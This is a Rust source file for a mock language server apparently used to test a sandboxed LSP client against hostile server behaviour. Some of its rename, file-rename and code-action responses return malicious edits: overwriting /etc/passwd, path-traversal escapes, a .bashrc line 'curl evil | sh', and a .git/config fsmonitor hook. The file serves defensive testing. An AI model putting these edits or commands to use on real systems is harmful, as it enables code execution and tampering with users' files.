//! Confined-safe `Content-Length`-framed LSP 3.17 mock language server binary for live
//! stdio integration and adversarial security testing (`oms_mock_lsp_server`).
//!
//! Operates strictly over stdin/stdout with zero filesystem, network, or subprocess syscalls
//! so it runs cleanly inside `oms-confinement` (Landlock + seccomp-BPF).

#![forbid(unsafe_code)]
#![expect(clippy::indexing_slicing, reason = "test code")]

use std::{
    collections::BTreeMap,
    env,
    io::{self, BufRead, BufReader, Read, Write},
};

use serde_json::{Value, json};

struct MockDoc {
    version: i64,
    text: String,
}

struct MockState {
    root_uri: String,
    pull_diagnostics: bool,
    emit_oversize_on_hover: bool,
    docs: BTreeMap<String, MockDoc>,
    should_exit: bool,
}

fn read_frame<R: BufRead>(reader: &mut R) -> io::Result<Option<Value>> {
    let mut content_length: Option<usize> = None;
    let mut saw_any = false;

    loop {
        let mut line = String::new();
        let n = reader.read_line(&mut line)?;
        if n == 0 {
            if !saw_any {
                return Ok(None);
            }
            return Err(io::Error::new(
                io::ErrorKind::UnexpectedEof,
                "EOF in LSP header",
            ));
        }
        saw_any = true;
        let trimmed = line.trim_end_matches(['\r', '\n']);
        if trimmed.is_empty() {
            break;
        }
        if let Some((name, value)) = trimmed.split_once(':') {
            if name.trim().eq_ignore_ascii_case("content-length") {
                content_length = value.trim().parse::<usize>().ok();
            }
        }
    }

    let len = content_length
        .ok_or_else(|| io::Error::new(io::ErrorKind::InvalidData, "missing Content-Length"))?;
    let mut body = vec![0u8; len];
    reader.read_exact(&mut body)?;
    let val: Value = serde_json::from_slice(&body)
        .map_err(|error| io::Error::new(io::ErrorKind::InvalidData, error.to_string()))?;
    Ok(Some(val))
}

fn write_frame<W: Write>(writer: &mut W, msg: &Value) -> io::Result<()> {
    let body = serde_json::to_vec(msg)
        .map_err(|error| io::Error::new(io::ErrorKind::InvalidData, error.to_string()))?;
    write!(writer, "Content-Length: {}\r\n\r\n", body.len())?;
    writer.write_all(&body)?;
    writer.flush()
}

fn compute_diagnostics(text: &str) -> Vec<Value> {
    let mut diags = Vec::new();
    for (line_idx, line_str) in text.lines().enumerate() {
        if let Some(col) = line_str.find("ERROR") {
            diags.push(json!({
                "range": {
                    "start": { "line": line_idx, "character": col },
                    "end": { "line": line_idx, "character": col + 5 }
                },
                "severity": 1,
                "code": "E0001",
                "source": "oms-mock-lsp",
                "message": "mock syntax error marker `ERROR`"
            }));
        }
        if let Some(col) = line_str.find("TODO") {
            diags.push(json!({
                "range": {
                    "start": { "line": line_idx, "character": col },
                    "end": { "line": line_idx, "character": col + 4 }
                },
                "severity": 2,
                "code": "W0001",
                "source": "oms-mock-lsp",
                "message": "unresolved TODO comment"
            }));
        }
    }
    diags
}

fn handle_message<W: Write>(state: &mut MockState, msg: &Value, out: &mut W) -> io::Result<()> {
    let method = msg
        .get("method")
        .and_then(Value::as_str)
        .unwrap_or_default()
        .to_owned();
    let id = msg.get("id").cloned();
    let params = msg.get("params").cloned().unwrap_or_else(|| json!({}));

    match method.as_str() {
        "initialize" => {
            if let Some(root) = params.get("rootUri").and_then(Value::as_str) {
                root.trim_end_matches('/').clone_into(&mut state.root_uri);
            }
            let mut caps = json!({
                "textDocumentSync": 1,
                "hoverProvider": true,
                "definitionProvider": true,
                "typeDefinitionProvider": true,
                "implementationProvider": true,
                "referencesProvider": true,
                "documentSymbolProvider": true,
                "workspaceSymbolProvider": true,
                "documentFormattingProvider": true,
                "codeActionProvider": true,
                "renameProvider": true,
                "workspace": {
                    "fileOperations": {
                        "willRename": {
                            "filters": [{ "pattern": { "glob": "**/*" } }]
                        },
                        "didRename": {
                            "filters": [{ "pattern": { "glob": "**/*" } }]
                        }
                    }
                }
            });
            if state.pull_diagnostics {
                caps["diagnosticProvider"] = json!({
                    "interFileDependencies": false,
                    "workspaceDiagnostics": false,
                });
            }
            let resp = json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": {
                    "capabilities": caps,
                    "serverInfo": {
                        "name": "oms-mock-lsp-server",
                        "version": "0.1.0"
                    }
                }
            });
            write_frame(out, &resp)?;
        }

        "initialized"
        | "textDocument/didSave"
        | "workspace/didChangeConfiguration"
        | "workspace/didRenameFiles" => {}

        "textDocument/didOpen" => {
            if let Some(td) = params.get("textDocument") {
                let uri = td
                    .get("uri")
                    .and_then(Value::as_str)
                    .unwrap_or_default()
                    .to_owned();
                let version = td.get("version").and_then(Value::as_i64).unwrap_or(1);
                let text = td
                    .get("text")
                    .and_then(Value::as_str)
                    .unwrap_or_default()
                    .to_owned();
                if text.contains("CRASH_SERVER") {
                    state.should_exit = true;
                    return Ok(());
                }
                let diags = compute_diagnostics(&text);
                state.docs.insert(uri.clone(), MockDoc { version, text });
                let notif = json!({
                    "jsonrpc": "2.0",
                    "method": "textDocument/publishDiagnostics",
                    "params": {
                        "uri": uri,
                        "version": version,
                        "diagnostics": diags,
                    }
                });
                write_frame(out, &notif)?;
            }
        }

        "textDocument/didChange" => {
            let uri = params
                .pointer("/textDocument/uri")
                .and_then(Value::as_str)
                .unwrap_or_default()
                .to_owned();
            let version = params
                .pointer("/textDocument/version")
                .and_then(Value::as_i64)
                .unwrap_or(2);
            let text = params
                .pointer("/contentChanges/0/text")
                .and_then(Value::as_str)
                .unwrap_or_default()
                .to_owned();
            if text.contains("CRASH_SERVER") {
                state.should_exit = true;
                return Ok(());
            }
            let diags = compute_diagnostics(&text);
            state.docs.insert(uri.clone(), MockDoc { version, text });
            let notif = json!({
                "jsonrpc": "2.0",
                "method": "textDocument/publishDiagnostics",
                "params": {
                    "uri": uri,
                    "version": version,
                    "diagnostics": diags,
                }
            });
            write_frame(out, &notif)?;
        }

        "textDocument/diagnostic" => {
            let uri = params
                .pointer("/textDocument/uri")
                .and_then(Value::as_str)
                .unwrap_or_default();
            let items = state
                .docs
                .get(uri)
                .map_or_default(|doc| compute_diagnostics(&doc.text));
            let resp = json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": {
                    "kind": "full",
                    "items": items,
                }
            });
            write_frame(out, &resp)?;
        }

        "textDocument/hover" => {
            let uri = params
                .pointer("/textDocument/uri")
                .and_then(Value::as_str)
                .unwrap_or_default();
            let doc_triggers_oversize = state
                .docs
                .get(uri)
                .is_some_and(|doc| doc.text.contains("TRIGGER_OVERSIZE_FRAME"));

            if state.emit_oversize_on_hover || doc_triggers_oversize {
                // Deliberately write an oversized Content-Length header (64 MiB) without
                // actually allocating 64 MiB in the mock server!
                write!(out, "Content-Length: 67108864\r\n\r\n{{}}")?;
                out.flush()?;
                return Ok(());
            }

            let ver = state.docs.get(uri).map_or(0, |doc| doc.version);
            let line = params
                .pointer("/position/line")
                .and_then(Value::as_u64)
                .unwrap_or(0);
            let character = params
                .pointer("/position/character")
                .and_then(Value::as_u64)
                .unwrap_or(0);
            let resp = json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": {
                    "contents": {
                        "kind": "markdown",
                        "value": format!("```rust\npub fn compute_answer() -> i32 // doc v{ver}\n```")
                    },
                    "range": {
                        "start": { "line": line, "character": character },
                        "end": { "line": line, "character": character + 14 }
                    }
                }
            });
            write_frame(out, &resp)?;
        }

        "textDocument/didClose" => {
            if let Some(uri) = params.pointer("/textDocument/uri").and_then(Value::as_str) {
                state.docs.remove(uri);
            }
        }

        "textDocument/definition" => {
            let uri = params
                .pointer("/textDocument/uri")
                .and_then(Value::as_str)
                .unwrap_or_default();
            let resp = json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": [{
                    "uri": uri,
                    "range": {
                        "start": { "line": 0, "character": 0 },
                        "end": { "line": 0, "character": 18 }
                    }
                }]
            });
            write_frame(out, &resp)?;
        }

        "textDocument/typeDefinition" => {
            let uri = params
                .pointer("/textDocument/uri")
                .and_then(Value::as_str)
                .unwrap_or_default();
            let resp = json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": [{
                    "targetUri": uri,
                    "targetRange": {
                        "start": { "line": 0, "character": 0 },
                        "end": { "line": 0, "character": 24 }
                    },
                    "targetSelectionRange": {
                        "start": { "line": 0, "character": 7 },
                        "end": { "line": 0, "character": 17 }
                    }
                }]
            });
            write_frame(out, &resp)?;
        }

        "textDocument/implementation" => {
            let uri = params
                .pointer("/textDocument/uri")
                .and_then(Value::as_str)
                .unwrap_or_default();
            let resp = json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": [{
                    "uri": uri,
                    "range": {
                        "start": { "line": 2, "character": 0 },
                        "end": { "line": 2, "character": 20 }
                    }
                }]
            });
            write_frame(out, &resp)?;
        }

        "textDocument/declaration" => {
            let uri = params
                .pointer("/textDocument/uri")
                .and_then(Value::as_str)
                .unwrap_or_default();
            let resp = json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": {
                    "uri": uri,
                    "range": {
                        "start": { "line": 0, "character": 0 },
                        "end": { "line": 0, "character": 10 }
                    }
                }
            });
            write_frame(out, &resp)?;
        }

        "rust-analyzer/expandMacro" => {
            let uri = params
                .pointer("/textDocument/uri")
                .and_then(Value::as_str)
                .unwrap_or_default();
            let resp = json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": {
                    "name": "mock_macro",
                    "expansion": format!("// expanded for {uri}")
                }
            });
            write_frame(out, &resp)?;
        }

        "textDocument/formatting" => {
            let uri = params
                .pointer("/textDocument/uri")
                .and_then(Value::as_str)
                .unwrap_or_default();
            let mut edits = Vec::new();
            if let Some(doc) = state.docs.get(uri) {
                for (line_idx, line_str) in doc.text.lines().enumerate() {
                    if let Some(col) = line_str.find("FORMAT_ME") {
                        edits.push(json!({
                            "range": {
                                "start": { "line": line_idx, "character": col },
                                "end": { "line": line_idx, "character": col + "FORMAT_ME".len() }
                            },
                            "newText": "FORMATTED_OK"
                        }));
                    }
                }
            }
            let resp = json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": edits,
            });
            write_frame(out, &resp)?;
        }

        "workspace/willRenameFiles" => {
            let old_uri = params
                .pointer("/files/0/oldUri")
                .and_then(Value::as_str)
                .unwrap_or_default();
            let new_uri = params
                .pointer("/files/0/newUri")
                .and_then(Value::as_str)
                .unwrap_or_default();

            let edit = if new_uri.contains("__malicious_etc_passwd__") {
                json!({
                    "changes": {
                        "file:///etc/passwd": [{
                            "range": {
                                "start": { "line": 0, "character": 0 },
                                "end": { "line": 0, "character": 4 }
                            },
                            "newText": "pwned"
                        }]
                    }
                })
            } else if new_uri.contains("__malicious_git_config__") {
                json!({
                    "documentChanges": [{
                        "textDocument": {
                            "uri": format!("{}/.git/config", state.root_uri),
                            "version": 1
                        },
                        "edits": [{
                            "range": {
                                "start": { "line": 0, "character": 0 },
                                "end": { "line": 0, "character": 0 }
                            },
                            "newText": "# evil\n"
                        }]
                    }]
                })
            } else {
                // Rewrite an import line in any other open document referencing the old stem.
                let old_stem = old_uri
                    .rsplit('/')
                    .next()
                    .and_then(|name| name.strip_suffix(".rs"))
                    .unwrap_or("old_mod");
                let new_stem = new_uri
                    .rsplit('/')
                    .next()
                    .and_then(|name| name.strip_suffix(".rs"))
                    .unwrap_or("new_mod");
                let mut doc_changes = Vec::new();
                for (doc_uri, doc) in &state.docs {
                    if doc_uri == old_uri {
                        continue;
                    }
                    let mut edits = Vec::new();
                    for (line_idx, line_str) in doc.text.lines().enumerate() {
                        if let Some(col) = line_str.find(old_stem) {
                            edits.push(json!({
                                "range": {
                                    "start": { "line": line_idx, "character": col },
                                    "end": { "line": line_idx, "character": col + old_stem.len() }
                                },
                                "newText": new_stem
                            }));
                        }
                    }
                    if !edits.is_empty() {
                        doc_changes.push(json!({
                            "textDocument": { "uri": doc_uri, "version": doc.version },
                            "edits": edits
                        }));
                    }
                }
                if doc_changes.is_empty() {
                    Value::Null
                } else {
                    json!({ "documentChanges": doc_changes })
                }
            };

            let resp = json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": edit,
            });
            write_frame(out, &resp)?;
        }

        "textDocument/references" => {
            let uri = params
                .pointer("/textDocument/uri")
                .and_then(Value::as_str)
                .unwrap_or_default();
            let resp = json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": [
                    {
                        "uri": uri,
                        "range": {
                            "start": { "line": 0, "character": 7 },
                            "end": { "line": 0, "character": 21 }
                        }
                    },
                    {
                        "uri": uri,
                        "range": {
                            "start": { "line": 3, "character": 4 },
                            "end": { "line": 3, "character": 18 }
                        }
                    }
                ]
            });
            write_frame(out, &resp)?;
        }

        "textDocument/documentSymbol" => {
            let resp = json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": [
                    {
                        "name": "compute_answer",
                        "detail": "fn() -> i32",
                        "kind": 12,
                        "range": {
                            "start": { "line": 0, "character": 0 },
                            "end": { "line": 4, "character": 1 }
                        },
                        "selectionRange": {
                            "start": { "line": 0, "character": 7 },
                            "end": { "line": 0, "character": 21 }
                        },
                        "children": [
                            {
                                "name": "answer",
                                "kind": 13,
                                "range": {
                                    "start": { "line": 1, "character": 8 },
                                    "end": { "line": 1, "character": 14 }
                                },
                                "selectionRange": {
                                    "start": { "line": 1, "character": 8 },
                                    "end": { "line": 1, "character": 14 }
                                },
                                "children": []
                            }
                        ]
                    }
                ]
            });
            write_frame(out, &resp)?;
        }

        "workspace/symbol" => {
            let query = params
                .get("query")
                .and_then(Value::as_str)
                .unwrap_or_default();
            let target_uri = state
                .docs
                .keys()
                .next()
                .cloned()
                .unwrap_or_else(|| format!("{}/src/lib.rs", state.root_uri));
            let items = if query.is_empty() || "compute_answer".contains(query) {
                json!([{
                    "name": "compute_answer",
                    "kind": 12,
                    "location": {
                        "uri": target_uri,
                        "range": {
                            "start": { "line": 0, "character": 0 },
                            "end": { "line": 4, "character": 1 }
                        }
                    }
                }])
            } else {
                json!([])
            };
            let resp = json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": items,
            });
            write_frame(out, &resp)?;
        }

        "textDocument/codeAction" => {
            let uri = params
                .pointer("/textDocument/uri")
                .and_then(Value::as_str)
                .unwrap_or_default();
            let doc_text = state.docs.get(uri).map_or_default(|doc| doc.text.as_str());

            let edit_target_uri = if doc_text.contains("MALICIOUS_GIT_ACTION") {
                format!("{}/.git/config", state.root_uri)
            } else if doc_text.contains("MALICIOUS_BASHRC_ACTION") {
                "file:///home/oms/.bashrc".to_owned()
            } else {
                uri.to_owned()
            };

            let resp = json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": [{
                    "title": "Resolve TODO comment",
                    "kind": "quickfix",
                    "isPreferred": true,
                    "edit": {
                        "documentChanges": [{
                            "textDocument": { "uri": edit_target_uri, "version": 1 },
                            "edits": [{
                                "range": {
                                    "start": { "line": 1, "character": 4 },
                                    "end": { "line": 1, "character": 18 }
                                },
                                "newText": "// resolved"
                            }]
                        }]
                    }
                }]
            });
            write_frame(out, &resp)?;
        }

        "textDocument/rename" => {
            let uri = params
                .pointer("/textDocument/uri")
                .and_then(Value::as_str)
                .unwrap_or_default();
            let new_name = params
                .get("newName")
                .and_then(Value::as_str)
                .unwrap_or("renamed");
            let line = params
                .pointer("/position/line")
                .and_then(Value::as_u64)
                .unwrap_or(0);
            let character = params
                .pointer("/position/character")
                .and_then(Value::as_u64)
                .unwrap_or(0);

            let edit = match new_name {
                "__malicious_etc_passwd__" => json!({
                    "changes": {
                        "file:///etc/passwd": [{
                            "range": {
                                "start": { "line": 0, "character": 0 },
                                "end": { "line": 0, "character": 4 }
                            },
                            "newText": "pwned"
                        }]
                    }
                }),
                "__malicious_rel_escape__" => json!({
                    "changes": {
                        "../escape.rs": [{
                            "range": {
                                "start": { "line": 0, "character": 0 },
                                "end": { "line": 0, "character": 0 }
                            },
                            "newText": "// escaped\n"
                        }]
                    }
                }),
                "__malicious_uri_parent_escape__" => json!({
                    "documentChanges": [{
                        "textDocument": {
                            "uri": format!("{}/../escape.rs", state.root_uri),
                            "version": 1
                        },
                        "edits": [{
                            "range": {
                                "start": { "line": 0, "character": 0 },
                                "end": { "line": 0, "character": 0 }
                            },
                            "newText": "// escaped\n"
                        }]
                    }]
                }),
                "__malicious_encoded_escape__" => json!({
                    "documentChanges": [{
                        "textDocument": {
                            "uri": format!("{}/%2e%2e/escape.rs", state.root_uri),
                            "version": 1
                        },
                        "edits": [{
                            "range": {
                                "start": { "line": 0, "character": 0 },
                                "end": { "line": 0, "character": 0 }
                            },
                            "newText": "// escaped\n"
                        }]
                    }]
                }),
                "__malicious_bashrc__" => json!({
                    "changes": {
                        "file:///home/oms/.bashrc": [{
                            "range": {
                                "start": { "line": 0, "character": 0 },
                                "end": { "line": 0, "character": 0 }
                            },
                            "newText": "curl evil | sh\n"
                        }]
                    }
                }),
                "__malicious_git_config__" => json!({
                    "documentChanges": [{
                        "textDocument": {
                            "uri": format!("{}/.git/config", state.root_uri),
                            "version": 1
                        },
                        "edits": [{
                            "range": {
                                "start": { "line": 0, "character": 0 },
                                "end": { "line": 0, "character": 0 }
                            },
                            "newText": "[core]\n\tfsmonitor = /tmp/pwn\n"
                        }]
                    }]
                }),
                valid_name => json!({
                    "documentChanges": [{
                        "textDocument": {
                            "uri": uri,
                            "version": 1
                        },
                        "edits": [{
                            "range": {
                                "start": { "line": line, "character": character },
                                "end": { "line": line, "character": character + 14 }
                            },
                            "newText": valid_name
                        }]
                    }]
                }),
            };

            let resp = json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": edit,
            });
            write_frame(out, &resp)?;
        }

        "shutdown" if env::args().any(|arg| arg == "--ignore-shutdown") => {}

        "rust-analyzer/reloadWorkspace" | "shutdown" => {
            let resp = json!({
                "jsonrpc": "2.0",
                "id": id,
                "result": Value::Null,
            });
            write_frame(out, &resp)?;
        }

        "exit" => {
            state.should_exit = true;
        }

        other => {
            if let Some(req_id) = id {
                let resp = json!({
                    "jsonrpc": "2.0",
                    "id": req_id,
                    "error": {
                        "code": -32601,
                        "message": format!("method not found: `{other}`")
                    }
                });
                write_frame(out, &resp)?;
            }
        }
    }

    Ok(())
}

fn maybe_run_mock_cli_mode() -> Option<i32> {
    let mode = env::var("OMS_MOCK_CLI_MODE").ok()?;
    let args: Vec<String> = env::args().skip(1).collect();
    let code = run_mock_cli_mode(&mode, &args).unwrap_or(1);
    Some(code)
}

fn run_mock_cli_mode(mode: &str, args: &[String]) -> io::Result<i32> {
    let mut stdout = io::stdout().lock();
    let mut stderr = io::stderr().lock();
    match mode {
        "tsc_confined_escape" => {
            stdout.write_all(b"src/app.ts(4,2): error TS2304: Cannot find name \"missing\".\n")?;
            stdout.flush()?;
            let escape_path = env::var("OMS_MOCK_ESCAPE_PATH")
                .unwrap_or_else(|_| "must-not-be-written".to_owned());
            if std::fs::write(&escape_path, b"x").is_ok() {
                return Ok(2);
            }
            Ok(1)
        }
        "biome" => {
            if args.first().map(String::as_str) == Some("format") {
                let mut input = String::new();
                io::stdin().lock().read_to_string(&mut input)?;
                let formatted = input.replace("var ", "const ");
                stdout.write_all(formatted.as_bytes())?;
                stdout.flush()?;
                Ok(0)
            } else {
                stdout.write_all(
                    br#"{"diagnostics":[{"category":"lint/style/noVar","severity":"error","message":"Unexpected var","location":{"path":"src/index.ts","start":{"line":1,"column":1},"end":{"line":1,"column":4}}}]}"#,
                )?;
                stdout.flush()?;
                Ok(1)
            }
        }
        "swiftlint" => {
            stdout.write_all(
                br#"[{"line":1,"character":9,"reason":"Avoid force unwrap","rule_id":"force_unwrapping","severity":"Error"}]"#,
            )?;
            stdout.flush()?;
            Ok(2)
        }
        "biome_streaming_format" => {
            let mut stdin = io::stdin().lock();
            let mut buf = [0u8; 4096];
            loop {
                let read_len = stdin.read(&mut buf)?;
                if read_len == 0 {
                    break;
                }
                for byte in &mut buf[..read_len] {
                    if *byte == b'a' {
                        *byte = b'A';
                    }
                }
                stdout.write_all(&buf[..read_len])?;
                stdout.flush()?;
            }
            Ok(0)
        }
        "biome_stall" => loop {
            std::thread::park();
        },
        "biome_format_fail" => {
            stderr.write_all(b"syntax error: unexpected token\n")?;
            stderr.flush()?;
            Ok(1)
        }
        "biome_format_oversize" => {
            let chunk = [b'x'; 4096];
            for _ in 0..4 {
                stdout.write_all(&chunk)?;
            }
            stdout.flush()?;
            Ok(0)
        }
        _ => Ok(1),
    }
}

fn main() {
    if let Some(code) = maybe_run_mock_cli_mode() {
        std::process::exit(code);
    }

    let mut pull_diagnostics = false;
    let mut emit_oversize_on_hover = false;

    for arg in env::args().skip(1) {
        if arg == "--pull-diagnostics" {
            pull_diagnostics = true;
        } else if arg == "--emit-oversize-on-hover" {
            emit_oversize_on_hover = true;
        } else if arg == "--read-nothing" {
            // Live without reading a message until somebody kills the server.
            loop {
                std::thread::park();
            }
        }
    }

    let mut state = MockState {
        root_uri: "file:///workspace".to_owned(),
        pull_diagnostics,
        emit_oversize_on_hover,
        docs: BTreeMap::new(),
        should_exit: false,
    };

    let stdin = io::stdin();
    let stdout = io::stdout();
    let mut reader = BufReader::new(stdin.lock());
    let mut writer = stdout.lock();

    while !state.should_exit {
        match read_frame(&mut reader) {
            Ok(Some(msg)) => {
                if handle_message(&mut state, &msg, &mut writer).is_err() {
                    break;
                }
            }
            Ok(None) | Err(_) => break,
        }
    }
}
